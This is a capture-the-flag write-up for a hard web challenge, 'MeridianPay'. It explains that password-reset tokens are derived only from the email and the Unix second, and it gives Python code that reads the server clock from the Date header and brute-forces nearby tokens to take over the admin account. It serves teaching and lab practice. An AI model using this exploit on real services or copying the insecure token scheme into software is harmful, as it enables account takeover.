# MeridianPay: Writeup (Web, Hard)

**Flag:** `flag{pr3d1ct4bl3_r3s3t_t0k3ns_t4k3_0v3r_4ccounts}`
**Bug class:** Predictable password-reset token → account takeover
**Skills:** analysing a reset flow, recognising a non-random token, recomputing it from the server clock

## Recon

A normal banking login with a "Forgot password?" link. The reset flow is:
- `POST /forgot` with an email → "if an account exists, a link is on its way"
  (no user enumeration, and the token is emailed, not shown).
- `POST /reset` with `email`, `token`, `password` → sets a new password if the
  token matches the one on file for that email.

You can't read the admin's email, so the question is whether the token can be
**predicted** instead of intercepted.

## The vulnerability

The token is generated like this:

```python
token = sha256(f"{email}:{int(time.time())}").hexdigest()[:20]
```

No secret key, no random component - just the account email (known) and the
current Unix second. Anything a server exposes about its clock therefore leaks
the token. HTTP responses include a `Date` header, which gives the server time
to the second.

## Exploitation

1. **Trigger a reset for the target** and capture the clock:
   ```python
   r = requests.post(BASE+"/forgot", data={"email": ADMIN})
   server_epoch = int(parsedate_to_datetime(r.headers["Date"]).timestamp())
   ```
2. **Recompute the token** for a few seconds around that time (to cover any
   skew) and submit each to `/reset` until one is accepted:
   ```python
   for d in range(-5, 6):
       tok = sha256(f"{ADMIN}:{server_epoch+d}".encode()).hexdigest()[:20]
       if "Password updated" in requests.post(BASE+"/reset",
               data={"email":ADMIN,"token":tok,"password":"newpass123"}).text:
           break
   ```
3. **Log in** as the admin with the new password and read the master recovery
   key (the flag) on the treasury dashboard.

Reference solver: `python3 solve.py http://HOST:PORT` (typically matches on the
exact second, offset 0).
